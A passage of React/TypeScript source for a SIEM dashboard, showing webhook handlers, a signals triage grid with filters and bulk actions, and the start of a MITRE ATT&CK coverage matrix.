    } finally {
      setWhBusy(false);
    }
  };

  const handleDeleteWebhook = async (id: string) => {
    if (webhooksForbidden) return;
    setWhBusy(true);
    try {
      await api.deleteAlertWebhook(id);
      setWebhooks((prev) => (prev ?? []).filter((w) => w.id !== id));
      toast.info('Alert webhook deleted');
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:delete_webhook',
        detail: { webhookId: id },
      });
    } catch (err) {
      setWhError(err instanceof Error ? err.message : 'Failed to delete alert webhook.');
    } finally {
      setWhBusy(false);
    }
  };

  const handleTestWebhook = async (id: string) => {
    if (webhooksForbidden) return;
    setWhBusy(true);
    setWhError(null);
    try {
      const res = await api.testAlertWebhook(id);
      setWhTestResult((prev) => ({
        ...prev,
        [id]: { ok: Boolean(res.ok), text: `HTTP ${res.status_code} OK` },
      }));
      toast.success(`Test sitrep delivered (HTTP ${res.status_code})`);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Delivery failed';
      setWhTestResult((prev) => ({ ...prev, [id]: { ok: false, text: msg } }));
      toast.error(msg);
    } finally {
      setWhBusy(false);
    }
  };

  const toggleWhEvent = (ev: string) => {
    setWhEvents((prev) =>
      prev.includes(ev) ? prev.filter((item) => item !== ev) : [...prev, ev]
    );
  };

  const anyLoading =
    signalsLoading ||
    mitreLoading ||
    entitiesLoading ||
    rulesLoading ||
    casesLoading ||
    webhooksLoading;

  const allSignalsSelected =
    sortedSignals.length > 0 && signalSelection.selected.length === sortedSignals.length;

  const virtualRows = sigVirtual.items;

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 12, minWidth: 0 }}>
      <div className="sbx-view-header">
        <div className="sbx-view-title-group">
          <h1 className="sbx-view-title">SIEM</h1>
          {anyLoading && <SectionSpinner label="Syncing" />}
        </div>
        <div className="sbx-view-actions">
          <button
            type="button"
            className="sbx-btn"
            onClick={syncAllSections}
            disabled={anyLoading}
          >
            <IconRefresh size={13} /> Sync SIEM
          </button>
        </div>
      </div>

      <Tabs<SiemTabId>
        value={tab}
        onValueChange={(nextTab, details) => {
          if (!nextTab) return;
          if (!guardAgentChange(details, { allowAgent: true, label: `SIEM tab ${nextTab}` })) {
            return;
          }
          switchTab(nextTab, details.reason === 'list-navigation');
        }}
      >
        <div className="sbx-panel">
          <div className="sbx-panel-header">
            <TabsList aria-label="SIEM workspace sections" className="sbx-tabs">
              <TabsTab value="signals" className={`sbx-tab ${tab === 'signals' ? 'active' : ''}`}>
                Signals Queue ({signals === null && signalsLoading ? '…' : formatCompactCount(visibleSignals.length)})
              </TabsTab>
              <TabsTab value="mitre" className={`sbx-tab ${tab === 'mitre' ? 'active' : ''}`}>
                MITRE ATT&amp;CK
              </TabsTab>
              <TabsTab value="entities" className={`sbx-tab ${tab === 'entities' ? 'active' : ''}`}>
                Entity Risk ({entities === null && entitiesLoading ? '…' : formatCompactCount(entityList.length)})
              </TabsTab>
              <TabsTab value="rules" className={`sbx-tab ${tab === 'rules' ? 'active' : ''}`}>
                Rule Studio &amp; Replay
              </TabsTab>
              <TabsTab value="cases" className={`sbx-tab ${tab === 'cases' ? 'active' : ''}`}>
                Caseboard ({cases === null && casesLoading ? '…' : formatCompactCount(caseList.length)})
              </TabsTab>
              <TabsTab value="webhooks" className={`sbx-tab ${tab === 'webhooks' ? 'active' : ''}`}>
                Alert Webhooks
              </TabsTab>
              <TabsIndicator />
            </TabsList>
          </div>
        </div>

        {error && <div className="sbx-toast" role="alert">{error}</div>}
        {statusNotice && (
          <div
            style={{
              padding: '7px 12px',
              borderRadius: 6,
              background: 'var(--sev-ok-dim)',
              border: '1px solid rgba(16, 185, 129, 0.4)',
              color: 'var(--sev-ok)',
              display: 'flex',
              justifyContent: 'space-between',
              fontSize: 12,
            }}
          >
            <span>{statusNotice}</span>
            <button
              type="button"
              className="sbx-btn sbx-btn-xs"
              onClick={() => setStatusNotice(null)}
            >
              Dismiss
            </button>
          </div>
        )}

        {/* 1. SIGNALS QUEUE */}
        <TabsPanel value="signals">
          {tab === 'signals' && (
            <div
              key="signals"
              className="sbx-panel sbx-tab-stage sbx-section-dim"
              data-instant={tabInstant ? 'true' : 'false'}
              data-refreshing={signalsLoading && signals !== null ? 'true' : 'false'}
            >
              <div className="sbx-panel-header">
                {signalSelection.selected.length > 0 ? (
                  <div className="sbx-m3a-bulk-inline" role="region" aria-label="Bulk signal triage actions">
                    <span className="mono" style={{ fontSize: 12, fontWeight: 600 }}>
                      {signalSelection.selected.length} signal
                      {signalSelection.selected.length === 1 ? '' : 's'} selected
                    </span>
                    <div className="sbx-m3a-bulk-actions">
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        disabled={isDemo}
                        title={isDemo ? 'Read-only demo: sign in as admin to triage signals' : undefined}
                        onClick={() => void handleBulkTriage(signalSelection.selected, 'triaging')}
                      >
                        Acknowledge selected
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        disabled={isDemo}
                        title={isDemo ? 'Read-only demo: sign in as admin to triage signals' : undefined}
                        onClick={() =>
                          setPendingBulkSignalAction({
                            ids: [...signalSelection.selected],
                            action: 'resolve',
                          })
                        }
                      >
                        Resolve selected
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        disabled={isDemo}
                        title={isDemo ? 'Read-only demo: sign in as admin to suppress signals' : undefined}
                        onClick={() =>
                          setPendingBulkSignalAction({
                            ids: [...signalSelection.selected],
                            action: 'suppress',
                          })
                        }
                      >
                        Suppress selected
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-primary sbx-btn-xs"
                        disabled={isDemo}
                        title={isDemo ? 'Read-only demo: sign in as admin to create cases' : undefined}
                        onClick={() => {
                          const selectedSet = new Set(signalSelection.selected);
                          openPromoteModal(sortedSignals.filter((s) => selectedSet.has(s.id)));
                        }}
                      >
                        Promote selected to Case
                      </button>
                      <button
                        type="button"
                        className="sbx-btn sbx-btn-xs"
                        onClick={() => signalSelection.setSelected([])}
                      >
                        Clear selection
                      </button>
                    </div>
                  </div>
                ) : (
                  <>
                    <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
                      <span className="sbx-panel-title">Streaming detection signals</span>
                      <Select
                        ariaLabel="Signal Severity Filter"
                        value={severityFilter}
                        options={[
                          { value: 'all', label: 'All Severities' },
                          { value: 'critical', label: 'Critical' },
                          { value: 'high', label: 'High' },
                          { value: 'medium', label: 'Medium' },
                          { value: 'low', label: 'Low' },
                        ]}
                        onChange={(val) => {
                          setSeverityFilter(val);
                          onSyncRoute?.({ severity: val, replace: true });
                        }}
                      />
                      <Select
                        ariaLabel="Signal Status Filter"
                        value={statusFilter}
                        options={[
                          { value: 'all', label: 'All Statuses' },
                          { value: 'open', label: 'Open' },
                          { value: 'triaging', label: 'Triaging' },
                          { value: 'escalated', label: 'Escalated' },
                          { value: 'benign', label: 'Benign' },
                        ]}
                        onChange={(val) => {
                          setStatusFilter(val);
                          onSyncRoute?.({ status: val, replace: true });
                        }}
                      />
                      {techniqueFilter && (
                        <span className="sbx-badge sbx-badge-critical" style={{ gap: 6 }}>
                          MITRE: {techniqueFilter}
                          <button
                            type="button"
                            className="sbx-inline-dismiss"
                            aria-label="Clear MITRE filter"
                            onClick={() => {
                              setTechniqueFilter(null);
                              onSyncRoute?.({ technique: null, replace: true });
                            }}
                          >
                            <IconClose size={10} />
                          </button>
                        </span>
                      )}
                      {suppressedSignalIds.length > 0 && (
                        <button
                          type="button"
                          className="sbx-chip"
                          onClick={() => setSuppressedSignalIds([])}
                        >
                          Show {suppressedSignalIds.length} suppressed
                        </button>
                      )}
                      {signalsLoading && signals !== null && <SectionSpinner label="Loading" />}
                    </div>
                    <div
                      style={{
                        display: 'flex',
                        alignItems: 'center',
                        flexWrap: 'wrap',
                        gap: 6,
                        flex: '1 1 220px',
                        minWidth: 0,
                        maxWidth: 460,
                        width: '100%',
                      }}
                    >
                      <SiqlEditor
                        ariaLabel="Filter Signals SiQL"
                        mode="filter"
                        compact
                        defaultSignal="signals"
                        invalid={!signalFilterState.valid}
                        observedFields={signalObservedSchema.fields}
                        observedValues={signalObservedSchema.values}
                        placeholder='Filter signals, e.g. entity_type == "ip" or summary contains "SSH"'
                        value={signalSiqlFilter}
                        onChange={(val) => {
                          setSignalSiqlFilter(val);
                          onSyncRoute?.({ filter: val, replace: true });
                        }}
                        onSubmit={() => {
                          if (signalSiqlFilter.trim()) {
                            onPivotExplorer(
                              `signals | where ${signalSiqlFilter.trim()} | limit 200`
                            );
                          }
                        }}
                      />
                      {signalSiqlFilter.trim() && (
                        <button
                          type="button"
                          className="sbx-btn sbx-btn-xs"
                          onClick={() =>
                            onPivotExplorer(
                              `signals | where ${signalSiqlFilter.trim()} | limit 200`
                            )
                          }
                        >
                          Open in Explorer
                        </button>
                      )}
                    </div>
                  </>
                )}
              </div>

              <DataGrid
                aria-label="Streaming detection signals grid"
                className="sbx-m3a-data-grid"
                multiple
                value={signalSelection.selected}
                order={sortedSignalIds}
                onValueChange={(next, details) => {
                  if (!guardAgentChange(details, { allowAgent: true, isDemo, label: 'Select signals' })) {
                    return;
                  }
                  signalSelection.setSelected(next);
                }}
                sortKey={sigSortKey}
                sortDir={sigSortDir}
                onSortChange={(sort) => {
                  setSigSortKey((sort.key as SignalSortKey | null) ?? null);
                  setSigSortDir(sort.direction);
                }}
              >
                <div ref={sigVirtual.scrollerRef} className="sbx-m3a-grid-scroll sbx-scroll-x">
                  <div className="sbx-m3a-grid-inner">
                    <DataGridHeader>
                      <DataGridHeaderRow className="sbx-m3a-signals-cols">
                        <DataGridColumn value="select">
                          <div className="sbx-m3a-header-check-wrap">
                            <input
                              type="checkbox"
                              className="sbx-checkbox"
                              aria-label="Select all visible signals"
                              checked={allSignalsSelected}
                              onChange={() => signalSelection.toggleAll()}
                            />
                          </div>
                        </DataGridColumn>
                        <DataGridColumn value="timestamp" sortable>
                          Time
                        </DataGridColumn>
                        <DataGridColumn value="severity" sortable>
                          Severity
                        </DataGridColumn>
                        <DataGridColumn value="rule_title" sortable>
                          Rule &amp; Summary
                        </DataGridColumn>
                        <DataGridColumn value="entity" sortable>
                          Entity
                        </DataGridColumn>
                        <DataGridColumn value="mitre">MITRE</DataGridColumn>
                        <DataGridColumn value="status" sortable>
                          Status
                        </DataGridColumn>
                        <DataGridColumn value="actions">Actions</DataGridColumn>
                      </DataGridHeaderRow>
                    </DataGridHeader>

                    {signals === null && signalsLoading ? (
                      <div style={{ padding: 12 }}>
                        <ListSkeleton rows={5} />
                      </div>
                    ) : sortedSignals.length === 0 ? (
                      <DataGridEmpty>
                        <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'center', gap: 8, flexWrap: 'wrap' }}>
                          <span>No signals match active filters.</span>
                          {(severityFilter !== 'all' ||
                            statusFilter !== 'all' ||
                            techniqueFilter !== null ||
                            signalSiqlFilter.trim() !== '') && (
                            <button
                              type="button"
                              className="sbx-btn sbx-btn-xs"
                              onClick={() => {
                                setSeverityFilter('all');
                                setStatusFilter('all');
                                setTechniqueFilter(null);
                                setSignalSiqlFilter('');
                                onSyncRoute?.({
                                  severity: 'all',
                                  status: 'all',
                                  technique: null,
                                  filter: '',
                                  replace: true,
                                });
                              }}
                            >
                              Reset filters
                            </button>
                          )}
                        </div>
                      </DataGridEmpty>
                    ) : (
                      <DataGridBody
                        className="sbx-m3a-grid-virtual-body"
                        style={{ height: `${sigVirtual.totalSize}px` }}
                      >
                        {(virtualRows.length > 0
                          ? virtualRows
                          : sortedSignals.slice(0, 12).map((s, index) => ({
                              index,
                              key: s.id,
                              start: index * 82,
                              size: 82,
                            }))
                        ).map((item) => {
                          const sig = sortedSignals[item.index];
                          if (!sig) return null;
                          const attrsEntries = Object.entries(sig.attrs ?? {});
                          return (
                            <Menu key={sig.id}>
                              <MenuContextTrigger
                                render={
                                  <DataGridRow
                                    value={sig.id}
                                    ref={sigVirtual.measureRow(item.index)}
                                    className="sbx-m3a-virtual-row sbx-m3a-signals-cols sbx-fade-in"
                                    style={{ transform: `translateY(${item.start}px)` }}
                                  >
                                    <DataGridCell>
                                      <DataGridCheckbox
                                        value={sig.id}
                                        aria-label={`Select signal ${sig.rule_title} (${sig.id})`}
                                        onClick={() => signalSelection.toggle(sig.id)}
                                      />
                                    </DataGridCell>
                                    <DataGridCell className="mono" style={{ fontSize: 11.5, whiteSpace: 'nowrap' }}>
                                      <ExpandableSegment>{formatNsTimestamp(sig.timestamp)}</ExpandableSegment>
                                    </DataGridCell>
                                    <DataGridCell>
                                      <span className={`sbx-badge sbx-badge-${severityRank(sig.severity)}`}>
                                        {sig.severity}
                                      </span>
                                    </DataGridCell>
                                    <DataGridCell>
                                      <div className="sbx-m3a-grid-cell-stack">
                                        <div style={{ display: 'flex', alignItems: 'center', gap: 6, minWidth: 0 }}>
                                          <HoverCard>
                                            <HoverCardTrigger
                                              stopPropagation
                                              render={
                                                <button
                                                  type="button"
                                                  className="sbx-m3a-title-btn"
                                                  aria-label={`${sig.rule_title} — Rule summary (${sig.id})`}
                                                />
                                              }
                                            >
                                              <span style={{ overflow: 'hidden', textOverflow: 'ellipsis', whiteSpace: 'nowrap' }}>
                                                {sig.rule_title}
                                              </span>
                                            </HoverCardTrigger>
                                            <HoverCardContent stopPropagation side="bottom" align="start">
                                              <HoverCardArrow />
                                              <div className="sbx-ui-card-meta">
                                                <div className="sbx-ui-card-title">{sig.rule_title}</div>
                                                <div className="sbx-m3a-kv-grid">
                                                  <span className="sbx-m3a-kv-key">Rule ID</span>
                                                  <span className="sbx-m3a-kv-val">{sig.rule_id}</span>
                                                  <span className="sbx-m3a-kv-key">Dedup Key</span>
                                                  <span className="sbx-m3a-kv-val">{sig.dedup_key}</span>
                                                  <span className="sbx-m3a-kv-key">MITRE</span>
                                                  <span className="sbx-m3a-kv-val">
                                                    {(sig.mitre_techniques ?? []).join(', ') || 'unmapped'}
                                                  </span>
                                                  <span className="sbx-m3a-kv-key">Evidence</span>
                                                  <span className="sbx-m3a-kv-val">
                                                    {(sig.matched_log_seqs ?? []).length} logs ·{' '}
                                                    {(sig.matched_trace_ids ?? []).length} traces
                                                  </span>
                                                  {attrsEntries.slice(0, 3).map(([k, v]) => (
                                                    <React.Fragment key={k}>
                                                      <span className="sbx-m3a-kv-key">{k}</span>
                                                      <span className="sbx-m3a-kv-val">{v}</span>
                                                    </React.Fragment>
                                                  ))}
                                                </div>
                                              </div>
                                            </HoverCardContent>
                                          </HoverCard>

                                          <Popover>
                                            <PopoverTrigger
                                              stopPropagation
                                              render={
                                                <button
                                                  type="button"
                                                  className="sbx-m3a-info-chip-btn"
                                                  aria-label={`Inspect signal ${sig.id} details`}
                                                />
                                              }
                                            >
                                              <IconEye size={10} />
                                              Inspect
                                            </PopoverTrigger>
                                            <PopoverContent stopPropagation side="bottom" align="start">
                                              <PopoverArrow />
                                              <div className="sbx-m3a-popup-head">
                                                <PopoverTitle>{sig.rule_title}</PopoverTitle>
                                                <PopoverClose aria-label={`Close signal ${sig.id} inspector`}>
                                                  <IconClose size={11} />
                                                </PopoverClose>
                                              </div>
                                              <PopoverDescription>{sig.summary}</PopoverDescription>
                                              <div className="sbx-m3a-kv-grid">
                                                <span className="sbx-m3a-kv-key">Signal ID</span>
                                                <span className="sbx-m3a-kv-val">{sig.id}</span>
                                                <span className="sbx-m3a-kv-key">Rule ID</span>
                                                <span className="sbx-m3a-kv-val">{sig.rule_id}</span>
                                                <span className="sbx-m3a-kv-key">Tactics</span>
                                                <span className="sbx-m3a-kv-val">
                                                  {(sig.mitre_tactics ?? []).join(', ') || '—'}
                                                </span>
                                                {attrsEntries.map(([k, v]) => (
                                                  <React.Fragment key={k}>
                                                    <span className="sbx-m3a-kv-key">{k}</span>
                                                    <span className="sbx-m3a-kv-val">{v}</span>
                                                  </React.Fragment>
                                                ))}
                                              </div>
                                              <div className="sbx-m3a-popup-actions">
                                                <button
                                                  type="button"
                                                  className="sbx-btn sbx-btn-xs"
                                                  onClick={() =>
                                                    switchTab('rules', false, { ruleId: sig.rule_id })
                                                  }
                                                >
                                                  Open Rule Logic
                                                </button>
                                                {sig.entity_id && (
                                                  <button
                                                    type="button"
                                                    className="sbx-btn sbx-btn-xs"
                                                    onClick={() =>
                                                      onPivotExplorer(
                                                        `logs | search "${sig.entity_id}" | sort by timestamp desc | limit 200`
                                                      )
                                                    }
                                                  >
                                                    Entity Logs
                                                  </button>
                                                )}
                                              </div>
                                            </PopoverContent>
                                          </Popover>
                                        </div>

                                        <ExpandableSegment className="mono">
                                          <span style={{ fontSize: 11, color: 'var(--text-secondary)' }}>
                                            {sig.summary}
                                          </span>
                                        </ExpandableSegment>

                                        {(sig.matched_trace_ids ?? []).length > 0 && (
                                          <div style={{ display: 'flex', gap: 5, flexWrap: 'wrap' }}>
                                            {sig.matched_trace_ids!.map((tid) => (
                                              <button
                                                key={tid}
                                                type="button"
                                                className="sbx-btn sbx-btn-xs mono"
                                                aria-label={`Trace ${tid.slice(0, 10)}… (${sig.id})`}
                                                onClick={(e) => {
                                                  e.stopPropagation();
                                                  onJumpToTrace(tid, sig.attrs?.span_id);
                                                }}
                                              >
                                                <IconTraces size={10} />
                                                Trace {tid.slice(0, 10)}…
                                              </button>
                                            ))}
                                          </div>
                                        )}
                                      </div>
                                    </DataGridCell>
                                    <DataGridCell className="mono">
                                      {sig.entity_id ? (
                                        <button
                                          type="button"
                                          className="sbx-link-btn"
                                          style={{ width: '100%', textAlign: 'left' }}
                                          aria-label={`${sig.entity_type ?? 'entity'}:${sig.entity_id} — Filter logs for signal ${sig.id}`}
                                          onClick={(e) => {
                                            e.stopPropagation();
                                            onPivotExplorer(
                                              `logs | search "${sig.entity_id}" | sort by timestamp desc | limit 200`
                                            );
                                          }}
                                        >
                                          <ExpandableSegment>{`${sig.entity_type ?? 'entity'}:${sig.entity_id}`}</ExpandableSegment>
                                        </button>
                                      ) : (
                                        '—'
                                      )}
                                    </DataGridCell>
                                    <DataGridCell>
                                      <div className="sbx-pill-row">
                                        {(sig.mitre_techniques ?? []).map((t) => (
                                          <button
                                            key={t}
                                            type="button"
                                            className="sbx-badge sbx-badge-low"
                                            style={{ cursor: 'pointer' }}
                                            aria-label={`${t} — View technique for signal ${sig.id}`}
                                            onClick={(e) => {
                                              e.stopPropagation();
                                              switchTab('mitre', false, { technique: t });
                                            }}
                                          >
                                            {t}
                                          </button>
                                        ))}
                                      </div>
                                    </DataGridCell>
                                    <DataGridCell>
                                      <span
                                        className={`sbx-badge ${
                                          sig.status === 'benign'
                                            ? 'sbx-badge-ok'
                                            : sig.status === 'escalated'
                                            ? 'sbx-badge-critical'
                                            : sig.status === 'triaging'
                                            ? 'sbx-badge-medium'
                                            : 'sbx-badge-high'
                                        }`}
                                      >
                                        {sig.status}
                                      </span>
                                    </DataGridCell>
                                    <DataGridCell>
                                      <div className="sbx-m3a-grid-actions">
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-xs"
                                          disabled={isDemo}
                                          title={isDemo ? 'Read-only demo: sign in as admin to triage signals' : undefined}
                                          aria-label={`Triaging signal ${sig.rule_title} (${sig.id})`}
                                          onClick={(e) => {
                                            e.stopPropagation();
                                            void handleTriage(sig.id, 'triaging');
                                          }}
                                        >
                                          <IconClock size={11} /> Triaging
                                        </button>
                                        <button
                                          type="button"
                                          className="sbx-btn sbx-btn-xs"
                                          disabled={isDemo}
                                          title={isDemo ? 'Read-only demo: sign in as admin to create cases' : undefined}
                                          aria-label={`Promote to Case for signal ${sig.rule_title} (${sig.id})`}
                                          onClick={(e) => {
                                            e.stopPropagation();
                                            openPromoteModal([sig]);
                                          }}
                                        >
                                          <IconBriefcase size={11} /> Case
                                        </button>
                                        <MenuTrigger
                                          stopPropagation
                                          render={
                                            <button
                                              type="button"
                                              className="sbx-btn sbx-btn-xs"
                                              title="More signal actions"
                                              aria-label={`Signal actions menu for ${sig.rule_title} (${sig.id})`}
                                            />
                                          }
                                        >
                                          <IconMoreVertical size={12} />
                                        </MenuTrigger>
                                      </div>
                                    </DataGridCell>
                                  </DataGridRow>
                                }
                              />
                              <MenuContent stopPropagation>
                                <MenuGroup>
                                  <MenuGroupLabel>Signal Triage</MenuGroupLabel>
                                  <MenuItem disabled={isDemo} onSelect={() => void handleTriage(sig.id, 'triaging')}>
                                    Acknowledge (Triaging)
                                  </MenuItem>
                                  <MenuItem disabled={isDemo} onSelect={() => void handleTriage(sig.id, 'escalated')}>
                                    Escalate Severity
                                  </MenuItem>
                                  <MenuItem disabled={isDemo} onSelect={() => void handleTriage(sig.id, 'benign')}>
                                    Mark Benign / Resolve
                                  </MenuItem>
                                  <MenuItem
                                    disabled={isDemo}
                                    onSelect={() =>
                                      setPendingBulkSignalAction({ ids: [sig.id], action: 'suppress' })
                                    }
                                  >
                                    Suppress Signal
                                  </MenuItem>
                                  <MenuItem disabled={isDemo} onSelect={() => openPromoteModal([sig])}>
                                    Promote to Case
                                  </MenuItem>
                                </MenuGroup>
                                <MenuSeparator />
                                <MenuGroup>
                                  <MenuGroupLabel>Investigation</MenuGroupLabel>
                                  <MenuItem
                                    onSelect={() =>
                                      switchTab('rules', false, { ruleId: sig.rule_id })
                                    }
                                  >
                                    Inspect Rule in Studio
                                  </MenuItem>
                                  {sig.entity_id && (
                                    <MenuItem
                                      onSelect={() =>
                                        onPivotExplorer(
                                          `logs | search "${sig.entity_id}" | sort by timestamp desc | limit 200`
                                        )
                                      }
                                    >
                                      Pivot Entity in Explorer
                                    </MenuItem>
                                  )}
                                  {(sig.matched_trace_ids ?? []).length > 0 && (
                                    <MenuItem
                                      onSelect={() =>
                                        onJumpToTrace(sig.matched_trace_ids![0], sig.attrs?.span_id)
                                      }
                                    >
                                      Jump to Matched Trace
                                    </MenuItem>
                                  )}
                                  <MenuItem
                                    onSelect={() => copyTextToClipboard(sig.id, 'Signal ID')}
                                  >
                                    Copy Signal ID
                                    <MenuShortcut>ID</MenuShortcut>
                                  </MenuItem>
                                </MenuGroup>
                              </MenuContent>
                            </Menu>
                          );
                        })}
                      </DataGridBody>
                    )}
                  </div>
                </div>
              </DataGrid>
            </div>
          )}
        </TabsPanel>

        {/* 2. MITRE ATT&CK COVERAGE MATRIX */}
        <TabsPanel value="mitre">
          {tab === 'mitre' && (
            <div
              key="mitre"
              className="sbx-tab-stage"
              data-instant={tabInstant ? 'true' : 'false'}
              style={{ display: 'grid', gap: 12, minWidth: 0 }}
            >
              <div
                className="sbx-panel sbx-section-dim"
                data-refreshing={mitreLoading && mitre !== null ? 'true' : 'false'}
              >
                <div className="sbx-panel-header">
                  <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
                    <span className="sbx-panel-title">MITRE ATT&amp;CK matrix</span>
                    {mitreLoading && <SectionSpinner label="Loading" />}
                  </div>
                  <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
                    <span className="sbx-badge sbx-badge-critical">Active Signal</span>
                    <span className="sbx-badge sbx-badge-ok">Covered by Rule</span>
                  </div>
                </div>
                <div className="sbx-panel-body">
                  <div
                    ref={mitreViewportRef}
                    className="sbx-mitre-viewport"
                    data-testid="mitre-matrix-scroll"
                    data-has-inspector={selectedMitreCell ? 'true' : 'false'}
                  >
                    {mitre === null && mitreLoading ? (
                      <div className="sbx-mitre-grid" aria-busy="true">
                        {Array.from({ length: 8 }, (_, colIdx) => (
                          <div key={colIdx} className="sbx-mitre-col" style={{ paddingBottom: 6 }}>
                            <div className="sbx-mitre-col-head">
                              <SkeletonBar width={54} height={10} />
                              <SkeletonBar width={110} height={13} style={{ marginTop: 4 }} />
                            </div>
                            {Array.from({ length: 4 + (colIdx % 3) }, (__, rowIdx) => (
                              <div key={rowIdx} style={{ margin: 6 }}>
                                <SkeletonBar width="100%" height={68} radius={5} />
                              </div>
                            ))}
                          </div>
                        ))}
                      </div>
                    ) : (mitre?.tactics ?? []).length === 0 ? (
                      <div style={{ padding: 24, color: 'var(--text-muted)', textAlign: 'center' }}>
                        No MITRE tactics loaded.
                      </div>
                    ) : (
                      <div className="sbx-mitre-grid" role="region" aria-label="MITRE ATT&CK techniques matrix">
                        {mitre!.tactics.map((tactic) => (
                          <div key={tactic.id} className="sbx-mitre-col">
                            <div className="sbx-mitre-col-head">
                              <div className="mono" style={{ fontSize: 10, color: 'var(--text-muted)' }}>
                                {tactic.id}
                              </div>
                              <div>{tactic.name}</div>
                            </div>
                            {tactic.techniques.map((tech) => {
                              const cls =
                                tech.active_signals > 0
                                  ? 'active-alert'
                                  : tech.rule_count > 0
                                  ? 'covered'
                                  : '';
                              const isSel = selectedMitreCell?.id === tech.id;
                              const matchingSignals = signalList.filter((s) =>
                                (s.mitre_techniques ?? []).includes(tech.id)
                              );
                              const matchingRules = ruleList.filter((r) =>
                                (r.mitre_techniques ?? []).includes(tech.id)
                              );
                              const cellRovingProps = mitreRoving.getItemProps<HTMLButtonElement>(
                                tech.id,
                                {
                                  preferred: isSel,
                                  props: {
                                    onClick: () => {
                                      mitreRoving.remember(tech.id);
                                      const nextCell = isSel ? null : tech;
                                      setSelectedMitreCell(nextCell);
                                      onSyncRoute?.({
                                        tab: 'mitre',
                                        technique: nextCell ? nextCell.id : null,
                                        replace: false,
                                      });
                                    },
                                  },
                                }
                              );

                              return (
                                <div key={tech.id} className="sbx-m3a-mitre-cell-wrap">
                                  <HoverCard>
                                    <HoverCardTrigger
                                      render={
                                        <button
                                          type="button"
                                          data-testid={`mitre-cell-${tech.id}`}
                                          className={`sbx-mitre-cell ${cls} ${isSel ? 'selected' : ''}`}
                                          aria-pressed={isSel}
                                          {...cellRovingProps}
                                        />
                                      }
                                    >
                                      <div
                                        style={{
                                          display: 'flex',
                                          justifyContent: 'space-between',
                                          alignItems: 'center',
                                          gap: 6,
                                          marginBottom: 4,
                                        }}
                                      >
                                        <span
                                          className="mono"
                                          style={{ fontWeight: 600, fontSize: 11.5, flexShrink: 0 }}
                                        >
                                          {tech.id}
                                        </span>
                                        {tech.active_signals > 0 && (
                                          <span
                                            className="sbx-badge sbx-badge-critical"
                                            style={{ flexShrink: 0 }}
                                          >
                                            {formatCompactCount(tech.active_signals)} sig
                                          </span>
                                        )}
                                      </div>
                                      <div style={{ fontSize: 11.5, marginBottom: 5 }}>{tech.name}</div>
                                      <div
                                        className="mono"
                                        style={{ fontSize: 10.5, color: 'var(--text-muted)' }}
                                      >
                                        {formatCompactCount(tech.rule_count)} active{' '}
                                        {tech.rule_count === 1 ? 'rule' : 'rules'}
                                      </div>
                                    </HoverCardTrigger>
                                    <HoverCardContent side="right" align="start">
                                      <HoverCardArrow />
                                      <div className="sbx-ui-card-meta">
                                        <div className="sbx-ui-card-title">
                                          {tech.id}: {tech.name}
                                        </div>
                                        <div className="sbx-m3a-kv-grid">
                                          <span className="sbx-m3a-kv-key">Tactic</span>
                                          <span className="sbx-m3a-kv-val">
                                            {tactic.id} ({tactic.name})
                                          </span>
                                          <span className="sbx-m3a-kv-key">Covered Rules</span>
                                          <span className="sbx-m3a-kv-val">
                                            {formatNumber(tech.rule_count, 0)}
                                          </span>
                                          <span className="sbx-m3a-kv-key">Hit Count</span>
                                          <span className="sbx-m3a-kv-val">
                                            {formatNumber(tech.active_signals, 0)} active signals
                                          </span>
                                        </div>
                                        {matchingSignals.length > 0 && (
                                          <div style={{ marginTop: 6, display: 'grid', gap: 4 }}>
                                            <span className="sbx-kpi-label">Recent signals</span>
                                            {matchingSignals.slice(0, 2).map((ms) => (
                                              <div
                                                key={ms.id}
                                                className="mono"
                                                style={{
                                                  fontSize: 11,
                                                  color: 'var(--text-secondary)',
                                                }}
                                              >
                                                [{ms.severity}] {ms.rule_title}
                                              </div>
                                            ))}
                                          </div>
                                        )}
                                      </div>
                                    </HoverCardContent>
                                  </HoverCard>

                                  <Popover>
                                    <PopoverTrigger
                                      stopPropagation
                                      render={(triggerProps) => (
                                        <Tooltip content={`Inspect ${tech.id} coverage`}>
                                          <button
                                            type="button"
                                            {...triggerProps}
                                            className={
                                              triggerProps.className
                                                ? `${triggerProps.className} sbx-m3a-mitre-inspect-btn`
                                                : 'sbx-m3a-mitre-inspect-btn'
                                            }
                                            aria-label={`Inspect ${tech.id} ${tech.name} coverage`}
                                          >
                                            i
                                          </button>
                                        </Tooltip>
                                      )}
                                    />
                                    <PopoverContent stopPropagation side="right" align="start">
                                      <PopoverArrow />
                                      <div className="sbx-m3a-popup-head">
                                        <PopoverTitle>
                                          {tech.id}: {tech.name}
                                        </PopoverTitle>
                                        <PopoverClose aria-label={`Close ${tech.id} details`}>
                                          <IconClose size={11} />
                                        </PopoverClose>
                                      </div>
                                      <PopoverDescription>
                                        Tactic {tactic.id} ({tactic.name}) — {formatNumber(tech.rule_count, 0)}{' '}
                                        rules, {formatNumber(tech.active_signals, 0)} active hits.
                                      </PopoverDescription>
                                      {matchingRules.length > 0 && (
                                        <div style={{ marginTop: 8, display: 'grid', gap: 4 }}>
                                          <span className="sbx-kpi-label">Covered rules</span>
                                          {matchingRules.slice(0, 4).map((mr) => (
                                            <button
                                              key={mr.id}
                                              type="button"
                                              className="sbx-link-btn"
                                              style={{ fontSize: 11.5 }}
                                              onClick={() =>
                                                switchTab('rules', false, { ruleId: mr.id })
                                              }
                                            >
                                              {mr.title} ({mr.level})
                                            </button>
                                          ))}
                                        </div>
                                      )}
                                      {matchingSignals.length > 0 && (
                                        <div style={{ marginTop: 8, display: 'grid', gap: 4 }}>
                                          <span className="sbx-kpi-label">Recent signal previews</span>
                                          {matchingSignals.slice(0, 3).map((ms) => (
                                            <div
                                              key={ms.id}
                                              className="mono"
                                              style={{
                                                fontSize: 11,
                                                color: 'var(--text-secondary)',
                                                padding: '4px 6px',
                                                borderRadius: 4,
